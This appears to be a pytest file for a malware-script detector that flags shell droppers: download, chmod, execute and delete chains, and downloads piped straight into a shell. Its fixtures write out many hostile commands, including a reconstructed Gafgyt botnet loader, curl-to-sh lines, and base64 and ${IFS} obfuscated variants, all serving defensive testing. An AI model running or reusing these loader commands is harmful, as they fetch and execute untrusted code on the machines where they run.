"""Heuristic 3 (download, execute, remove) and heuristic 6 (download run directly), no AssemblyLine runtime."""

import base64
import time

import pytest

from dropperurls.chain import chain_flags, executed_downloads, statements

NAMES = ["7007c2", "414b84", "f73a42", "4ec6b1"]
# The shape of a real Gafgyt multi-architecture loader.
GAFGYT = ("#!/bin/bash\n" + "\n".join(
    f"wget http://198.51.100.61/{n}; curl -O http://198.51.100.61/{n}; chmod 777 {n}; ./{n} bc; "
    f"rm -rf {n}; rm -rf {n}.1"
    for n in NAMES) + "\n").encode()
ALL = {"chmod": True, "chmod_777": True, "execute": True, "delete": True}
NONE = {"chmod": False, "chmod_777": False, "execute": False, "delete": False}


def complete(flags: dict[str, bool]) -> bool:
    return flags["chmod"] and flags["execute"] and flags["delete"]


def test_gafgyt_loader_is_a_complete_chain():
    assert chain_flags(GAFGYT) == ALL


@pytest.mark.parametrize("script", [
    b"wget -O x http://198.51.100.7/a; chmod +x x; ./x; rm x\n",
    b"wget -q -Ox http://198.51.100.7/a; chmod u+x x; ./x; rm x\n",
    b"wget --output-document=x http://198.51.100.7/a; chmod 755 x; ./x; rm -f x\n",
    b"curl -s -o x http://198.51.100.7/a; chmod +x x; ./x; rm x\n",
    b"curl -fsSLo x http://198.51.100.7/a; chmod +x x; ./x; rm x\n",
    b"curl -s http://198.51.100.7/a > x; chmod +x x; ./x; rm x\n",
    b"curl -sO http://198.51.100.7/bin/x; chmod +x x; ./x; rm x\n",
    b"wget http://198.51.100.7/bin/x; chmod +x x; ./x; rm x\n",
    b"wget http://198.51.100.7/bin/x?v=2; chmod +x x; ./x; rm x\n",
    b"tftp -g -r x 198.51.100.7; chmod +x x; ./x; rm x\n",
    b"tftp 198.51.100.7 -c get x; chmod +x x; ./x; rm x\n",
    b"busybox wget http://198.51.100.7/a -O x; chmod +x x; ./x; rm x\n",
    b"ftpget 198.51.100.7 x remote; chmod +x x; ./x; rm x\n",
    # the file is run through an interpreter, from another directory, or with sudo/nohup
    b"wget -O x http://198.51.100.7/a; chmod +x x; sh x; rm x\n",
    b"wget -O x http://198.51.100.7/a; chmod +x x; bash ./x; rm x\n",
    b"wget -P /tmp http://198.51.100.7/x; chmod +x /tmp/x; nohup /tmp/x &\nrm /tmp/x\n",
    b"cd /tmp && wget -O /tmp/x http://198.51.100.7/a && chmod +x x && sudo ./x && rm -f x\n",
    # the name held in a variable
    b"OUT=/tmp/x\nwget -O $OUT http://198.51.100.7/a\nchmod +x $OUT\n$OUT\nrm -f $OUT\n",
    b'F="${TMPDIR:-/tmp}/x"\nwget -O "$F" http://198.51.100.7/a\nchmod +x "${F}"\n"$F"\nrm -f "$F"\n',
    b"U=http://198.51.100.7/bin/x\nwget $U\nchmod +x x; ./x; rm x\n",
    # an if/then/do keyword in front of the command
    b"wget -O x http://198.51.100.7/a\nif [ -f x ]; then chmod +x x; ./x; fi\nrm x\n",
])
def test_complete_chain_on_the_downloaded_file(script):
    assert complete(chain_flags(script)), script


def test_multi_architecture_loop_is_a_chain():
    script = (
        b"C2=http://198.51.100.9\n"
        b"for arch in x86 arm5 arm7 mips; do\n"
        b"  wget $C2/bins/$arch -O $arch; chmod +x $arch; ./$arch; rm $arch\n"
        b"done\n"
    )
    assert chain_flags(script) == {**ALL, "chmod_777": False}


def test_chmod_777_is_reported_only_for_the_downloaded_file():
    assert chain_flags(b"wget -O x http://198.51.100.7/a; chmod 777 x; ./x; rm x\n")["chmod_777"]
    assert not chain_flags(b"wget -O x http://198.51.100.7/a; chmod 777 y; chmod +x x; ./x; rm x\n")["chmod_777"]


# Installers fetch an archive or a binary and handle it under a different name. Each of these
# scripts contains chmod, an executed path and rm, but none of them acts on one downloaded file.
@pytest.mark.parametrize("name,script", [
    ("prose and a rm check",
     b"# Run it with: curl https://example.com/install.sh | sh for a quick install\n"
     b"sh is a shell. Use it.\n"
     b"need_cmd rm\n"
     b"curl -fsSL https://example.com/a.tgz -o a.tgz\n"
     b"chmod +x \"$BIN/tool\"\n"),
    ("download to one file, chmod and rm of others",
     b'code=$(curl -s -L "$url" -o "$destination")\n'
     b'wget -q -O "$destination" "$url"\n'
     b'chmod +x "$DOWNLOAD_FILE"\n"$INSTALL_DIR/dep" version\nrm "$temp"\n'),
    ("rm and sh on the next line", b"wget -O x http://198.51.100.7/a\nchmod +x x\nneed_cmd rm\n  y\nsh\n\nset -e\n"),
    ("positional parameters", b'dl() { curl -fsSL "$1" -o "$2"; }\nchmod +x "$2"\n"$2"\nrm "$2"\n'),
    ("downloaded name is never used",
     b"wget http://198.51.100.7/a.tgz\ntar xzf a.tgz\nchmod +x tool; ./tool; rm other\n"),
    ("same file name in two directories",
     b"curl -o /tmp/work/tool http://198.51.100.7/t\nchmod +x /usr/local/bin/tool\n"
     b"/usr/local/bin/tool\nrm /usr/local/bin/tool\n"),
    ("chmod without an execute bit", b"wget -O x http://198.51.100.7/a; chmod 644 x; ./x; rm x\n"),
    ("chmod removing the execute bit", b"wget -O x http://198.51.100.7/a; chmod -x x; ./x; rm x\n"),
    ("download to stdout", b"wget -qO- http://198.51.100.7/a | sh\nchmod +x x; ./x; rm x\n"),
    ("sh -c is not a script file", b"wget -O x http://198.51.100.7/a; chmod +x x; sh -c 'echo x'; rm x\n"),
    ("echoed commands", b"echo 'wget -O x http://198.51.100.7/a; chmod +x x; ./x; rm x'\n"),
    ("commented lines", b"wget -O x http://198.51.100.7/a\n# chmod +x x\n# ./x\n# rm x\n"),
    ("here-document text",
     b"wget -O x http://198.51.100.7/a\ncat <<EOF\nchmod +x x\n./x\nrm x\nEOF\n"),
    ("configure and docker --rm", b"./configure --prefix=/usr\ndocker run --rm alpine\nchmod +x configure\n"),
])
def test_benign_scripts_are_not_a_chain(name, script):
    assert not complete(chain_flags(script)), name


def test_download_in_a_decoded_layer_counts():
    inner = b"wget http://198.51.100.7/arm; chmod +x arm; ./arm; rm arm\n"
    assert complete(chain_flags(b"echo " + base64.b64encode(inner) + b" | base64 -d | sh\n"))


def test_ifs_obfuscation_does_not_hide_the_chain():
    assert complete(chain_flags(b"wget${IFS}-O${IFS}x${IFS}http://198.51.100.7/a;chmod${IFS}+x${IFS}x;./x;rm${IFS}x\n"))


# ---- Heuristic 6 ---------------------------------------------------------------------------

@pytest.mark.parametrize("script", [
    b"curl -fsSL http://x.example/i.sh | sh\n",
    b"curl -fsSL http://x.example/i.sh | bash\n",
    b"curl -fsSL http://x.example/i.sh | sudo -E bash -s -- -y\n",
    b"wget -qO- http://x.example/i.sh | sh\n",
    b"wget -q -O - http://x.example/i.sh | bash\n",
    b"busybox wget -qO- http://x.example/i.sh | sh\n",
    b"curl -s http://x.example/j | python3 -\n",
    b"curl -s http://x.example/j | perl\n",
    b"curl -s http://x.example/i.sh 2>&1 | sh\n",
    b"curl -s http://x.example/i.sh | tee /tmp/i.sh | sh\n",
    b"curl -fsSL http://x.example/i.sh \\\n  | sh\n",
    b"curl -fsSL http://x.example/i.sh |\n  sh\n",
    b'bash -c "$(curl -fsSL http://x.example/i.sh)"\n',
    b'sh -c "$(wget -qO- http://x.example/i.sh)"\n',
    b"sh -c `curl -s http://x.example/i.sh`\n",
    b"bash <(curl -s http://x.example/i.sh)\n",
    b"source <(curl -s http://x.example/i.sh)\n",
    b"eval $(curl -s http://x.example/i.sh)\n",
    b'eval "$(curl -fsSL http://x.example/i.sh)"\n',
    b'sh -c "curl -s http://x.example/i.sh | sh"\n',
    b"if curl -s http://x.example/i.sh | sh; then echo ok; fi\n",
    b"(curl -s http://x.example/i.sh | sh) &\n",
])
def test_download_run_directly_is_found(script):
    assert executed_downloads(script) == 1, script


@pytest.mark.parametrize("script", [
    b"# curl -fsSL http://x.example/i.sh | sh\n",
    b'echo "curl -fsSL http://x.example/i.sh | sh"\n',
    b"printf '%s\\n' 'curl http://x.example/i.sh | bash'\n",
    b"$ curl -fsSL http://x.example/i.sh | sh\n",
    b"cat <<EOF\ncurl -fsSL http://x.example/i.sh | sh\nEOF\n",
    b"curl -fsSL http://x.example/i.sh -o i.sh\nsh i.sh\n",
    b"curl -fsSL http://x.example/a.tgz | tar xz\n",
    b"curl -fsSL http://x.example/x -o x | sh\n",
    b"wget http://x.example/i.sh | sh\n",  # wget without -O- saves the file; the pipe carries progress text
    b"curl -s http://x.example/j | python3 -c 'import sys; print(sys.stdin.read())'\n",
    b"curl -s http://x.example/j | python3 -m json.tool\n",
    b"curl -s http://x.example/j | sh -c 'cat > /tmp/x'\n",
    b"curl -s http://x.example/j | sh run.sh\n",
    b"curl -s http://x.example/j | jq .\n",
    b"bash run.sh $(curl -s http://x.example/ip)\n",
    b'echo "$(curl -s http://x.example/ip)"\n',
    b"curl -s http://x.example/j; sh\n",
    b"sh | curl -s http://x.example/j\n",
    b"curl -s http://x.example/j > run.sh && sh run.sh\n",
])
def test_other_uses_of_a_download_are_not_direct_execution(script):
    assert executed_downloads(script) == 0, script


def test_each_pipeline_counts_once():
    assert executed_downloads(b"curl -s http://a.example/1 | sh\nwget -qO- http://b.example/2 | bash\n") == 2
    assert executed_downloads(b"curl -s http://a.example/1 | tee x | gunzip | sh\n") == 1


def test_direct_execution_is_found_after_decoding():
    encoded = base64.b64encode(b"curl -fsSL http://x.example/i.sh | sh")
    assert executed_downloads(b"echo " + encoded + b" | base64 -d | sh\n") >= 1


# ---- Statement splitting ---------------------------------------------------------------------

def test_statements_follow_shell_quoting_and_comments():
    parsed = statements(b"echo 'a; b' \"c | d\"; ls # rm x\nrm \\\n y\n")
    assert [words for words, _ in parsed] == [[b"echo", b"a; b", b"c | d"], [b"ls"], [b"rm", b"y"]]


@pytest.mark.parametrize("name,script", [
    ("many separators", b";" * 200000),
    ("many pipes", b"|" * 200000),
    ("unclosed quotes", b"'" * 100000),
    ("unclosed double quotes", b'"\\' * 50000),
    ("many downloads piped", b"curl http://x.example/a | " * 20000 + b"sh\n"),
    ("many downloads", b"wget -O x$N http://x.example/a$N; chmod +x x$N; ./x$N; rm x$N\n" * 5000),
    ("many unclosed substitutions", b"eval <( " * 20000 + b"\n"),
    ("many substitutions", b"eval $(curl x) " * 20000 + b"\n"),
    ("many here-documents", b"cat <<A\n" * 20000),
    ("deeply nested sh -c", b"sh -c \"" * 5000 + b"curl x | sh\n"),
    ("long whitespace", b" " * 200000 + b"\n"),
    ("many words", b"a " * 300000),
], ids=lambda value: value if isinstance(value, str) else "")
def test_pathological_files_are_analysed_quickly(name, script):
    start = time.monotonic()
    chain_flags(script)
    executed_downloads(script)
    assert time.monotonic() - start < 5, name
